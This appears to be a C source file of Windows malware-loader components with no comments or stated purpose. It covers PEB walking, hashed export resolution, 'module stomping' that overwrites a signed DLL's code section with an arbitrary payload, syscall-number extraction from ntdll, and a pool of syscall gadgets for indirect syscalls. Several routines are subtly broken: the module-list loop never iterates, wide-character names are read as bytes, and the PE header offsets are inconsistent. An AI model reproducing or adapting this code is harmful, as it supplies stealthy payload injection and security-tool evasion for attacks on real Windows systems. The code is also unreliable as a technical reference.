#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include <intrin.h>


static unsigned long _hash_string(const char* str) {
    unsigned long h = 5381;
    int c;
    while ((c = *str++)) h = ((h << 5) + h) + c;
    return h;
}

static void* _resolve_export(void* module, unsigned long hash_target) {
    if (!module) return 0;

    unsigned char* base = (unsigned char*)module;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));
        if (_hash_string((const char*)name_addr) == hash_target) {
            unsigned short ord = ords_ptr[i];
            return (void*)(base + *(unsigned int*)(funcs_ptr + (ord * 4)));
        }
    }

    return 0;
}


static void* _find_module_by_name(const char* dll_name) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void** ldr_ptr = (void**)((unsigned char*)peb + 0x18);
    void* ldr = *ldr_ptr;
    if (!ldr) return 0;

    void** list_ptr = (void**)((unsigned char*)ldr + 0x20);
    void* list_head = *list_ptr;
    void** entry = (void**)list_head;

    while (entry && entry != (void**)list_head) {
        void* base = *(void**)((unsigned char*)entry + 0x20);

        void** name_ptr = (void**)((unsigned char*)entry + 0x40);
        void* name_buf = *name_ptr;
        if (!name_buf) {
            entry = *(void***)entry;
            continue;
        }

        char cmp_name[256];
        unsigned char* src = (unsigned char*)name_buf;
        int i = 0;
        while (src[i] && i < 255) {
            cmp_name[i] = (char)src[i];
            i++;
        }
        cmp_name[i] = 0;

        char check_len = 0;
        while (dll_name[check_len]) check_len++;

        int match = 1;
        for (int j = 0; j <= check_len; j++) {
            if (cmp_name[j] != dll_name[j]) {
                match = 0;
                break;
            }
        }

        if (match) return base;

        entry = *(void***)entry;
    }

    return 0;
}

static unsigned char* _find_text_in_module(void* module_base, unsigned long* out_size) {
    unsigned char* base = (unsigned char*)module_base;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int nt_sig = *(unsigned int*)nt_hdr;
    if (nt_sig != 0x4550) return 0;

    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);
    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);

        if (current_sec[0] == '.' && current_sec[1] == 't' &&
            current_sec[2] == 'e' && current_sec[3] == 'x' &&
            current_sec[4] == 't') {

            unsigned long va = *(unsigned int*)(current_sec + 12);
            *out_size = *(unsigned int*)(current_sec + 8);
            return base + va;
        }
    }

    return 0;
}

static int _has_valid_signature(void* module_base) {
    unsigned char* base = (unsigned char*)module_base;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned char* nt_hdr = base + nt_offset;

    unsigned int cert_rva = *(unsigned int*)(nt_hdr + 0x98);
    return cert_rva != 0;
}


int _stomp_module(const char* target_dll, void* payload, unsigned long payload_size) {
    if (!target_dll || !payload || !payload_size) return 0;

    void* module_base = _find_module_by_name(target_dll);
    if (!module_base) return 0;

    if (!_has_valid_signature(module_base)) return 0;

    unsigned long text_size = 0;
    unsigned char* text_ptr = _find_text_in_module(module_base, &text_size);
    if (!text_ptr || !text_size) return 0;

    if (payload_size > text_size) return 0;

    DWORD old_protect = 0;
    if (!VirtualProtect(text_ptr, text_size, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    CopyMemory(text_ptr, payload, payload_size);

    DWORD tmp_protect = 0;
    VirtualProtect(text_ptr, text_size, old_protect, &tmp_protect);

    typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
    fn_flush flush_fn = (fn_flush)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtFlushInstructionCache");
    if (flush_fn) flush_fn((void*)-1, text_ptr, payload_size);

    return 1;
}


int _resolve_ssn(void* ntdll, const char* func_name, unsigned short* ssn) {
    if (!ntdll || !func_name || !ssn) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned int nt_sig = *(unsigned int*)(base + nt_offset);
    if (nt_sig != 0x4550) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int exp_rva = *(unsigned int*)(nt_hdr + 0x88);
    if (!exp_rva) return 0;

    unsigned char* exp_dir = base + exp_rva;
    unsigned int num_names = *(unsigned int*)(exp_dir + 0x18);
    unsigned char* names_ptr = base + *(unsigned int*)(exp_dir + 0x20);
    unsigned char* funcs_ptr = base + *(unsigned int*)(exp_dir + 0x1C);
    unsigned short* ords_ptr = (unsigned short*)(base + *(unsigned int*)(exp_dir + 0x24));

    for (unsigned int i = 0; i < num_names; i++) {
        unsigned char* name_addr = base + *(unsigned int*)(names_ptr + (i * 4));

        int match = 1;
        unsigned int j = 0;
        while (func_name[j] && name_addr[j]) {
            if (func_name[j] != name_addr[j]) {
                match = 0;
                break;
            }
            j++;
        }

        if (!match || func_name[j] != 0 || name_addr[j] != 0) continue;

        unsigned short ord = ords_ptr[i];
        unsigned char* func_addr = base + *(unsigned int*)(funcs_ptr + (ord * 4));

        unsigned char opcode_1 = func_addr[0];
        unsigned char opcode_2 = func_addr[1];

        if (opcode_1 == 0x4C && opcode_2 == 0x8B) {
            unsigned char ssn_byte = func_addr[4];
            unsigned char check_byte = func_addr[5];

            if (check_byte == 0xC3 || (check_byte == 0x90 && func_addr[6] == 0xC3)) {
                *ssn = (unsigned short)ssn_byte;
                return 1;
            }
        }
    }

    return 0;
}


void** _build_gadget_pool(void* ntdll, unsigned int* count) {
    if (!ntdll || !count) return 0;

    void** pool = (void**)malloc(256 * sizeof(void*));
    if (!pool) return 0;

    unsigned char* base = (unsigned char*)ntdll;
    unsigned char* text_start = base + 0x1000;
    unsigned char* text_end = base + 0x100000;
    unsigned int found = 0;

    for (unsigned char* ptr = text_start; ptr < text_end - 2; ptr++) {
        if (ptr[0] == 0x0F && ptr[1] == 0x05 && ptr[2] == 0xC3) {
            if (found < 256) {
                pool[found] = (void*)ptr;
                found++;
            }
        }
    }

    *count = found;
    return pool;
}
